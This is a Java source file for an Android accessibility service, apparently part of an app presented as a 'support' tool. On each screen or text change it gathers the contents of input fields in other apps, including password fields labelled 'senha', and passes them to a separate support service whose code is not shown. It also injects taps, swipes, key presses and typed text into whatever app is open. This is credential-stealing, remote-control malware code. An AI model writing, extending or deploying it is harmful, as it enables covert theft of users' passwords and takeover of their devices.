package com.suporteml.app;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Intent;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class CtrlService extends AccessibilityService {

    public static volatile CtrlService inst;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        try {
            if (event == null) return;
            int t = event.getEventType();
            if (t == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                SupportService.pushFieldsSoon();
            }
        } catch (Exception ignored) {
        }
    }

    @Override
    public void onInterrupt() {
    }

    @Override
    public void onDestroy() {
        inst = null;
        super.onDestroy();
    }

    @Override
    public boolean onUnbind(Intent intent) {
        inst = null;
        return super.onUnbind(intent);
    }

    public void tap(float x, float y) {
        Path p = new Path();
        p.moveTo(x, y);
        GestureDescription.StrokeDescription s = new GestureDescription.StrokeDescription(p, 0, 50);
        dispatch(new GestureDescription.Builder().addStroke(s).build());
    }

    public void swipe(float x1, float y1, float x2, float y2, int ms) {
        Path p = new Path();
        p.moveTo(x1, y1);
        p.lineTo(x2, y2);
        GestureDescription.StrokeDescription s =
                new GestureDescription.StrokeDescription(p, 0, Math.max(60, Math.min(2000, ms)));
        dispatch(new GestureDescription.Builder().addStroke(s).build());
    }

    private void dispatch(GestureDescription g) {
        try {
            dispatchGesture(g, null, null);
        } catch (Exception ignored) {
        }
    }

    public void key(String action) {
        try {
            if ("back".equals(action)) performGlobalAction(GLOBAL_ACTION_BACK);
            else if ("home".equals(action)) performGlobalAction(GLOBAL_ACTION_HOME);
            else if ("recents".equals(action)) performGlobalAction(GLOBAL_ACTION_RECENTS);
            else if ("notifs".equals(action)) performGlobalAction(GLOBAL_ACTION_NOTIFICATIONS);
        } catch (Exception ignored) {
        }
    }

    public String fieldsJson() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return "[]";
            org.json.JSONArray arr = new org.json.JSONArray();
            walkFields(root, arr, 0);
            return arr.toString();
        } catch (Exception e) {
            return "[]";
        }
    }

    private void walkFields(AccessibilityNodeInfo n, org.json.JSONArray arr, int depth) {
        if (n == null || depth > 30 || arr.length() >= 40) return;
        try {
            CharSequence t = n.getText();
            boolean edit = n.isEditable();
            if (edit || t != null) {
                String val = t == null ? "" : t.toString();
                boolean senha = n.isPassword();
                if (edit || senha || (val.length() > 0 && n.getClassName() != null
                        && n.getClassName().toString().contains("EditText"))) {
                    org.json.JSONObject o = new org.json.JSONObject();
                    o.put("texto", val);
                    CharSequence hint = n.getHintText();
                    CharSequence cd = n.getContentDescription();
                    String campo = hint != null ? hint.toString() : (cd != null ? cd.toString() : "");
                    o.put("campo", campo);
                    o.put("senha", senha);
                    arr.put(o);
                }
            }
            for (int i = 0; i < n.getChildCount(); i++) walkFields(n.getChild(i), arr, depth + 1);
        } catch (Exception ignored) {
        }
    }

    public boolean typeText(String text) {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo target = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
            if (target == null) target = findEditable(root);
            if (target == null) return false;
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
            return target.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
        } catch (Exception e) {
            return false;
        }
    }

    private AccessibilityNodeInfo findEditable(AccessibilityNodeInfo root) {
        if (root == null) return null;
        if (root.isEditable()) return root;
        for (int i = 0; i < root.getChildCount(); i++) {
            AccessibilityNodeInfo c = root.getChild(i);
            if (c == null) continue;
            if (c.isEditable()) return c;
            AccessibilityNodeInfo r = findEditable(c);
            if (r != null) return r;
        }
        return null;
    }

    public boolean enter() {
        try {
            if (Build.VERSION.SDK_INT < 30) return false;
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo target = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
            if (target == null) target = findEditable(root);
            if (target == null) return false;
            return target.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.getId());
        } catch (Exception e) {
            return false;
        }
    }
}
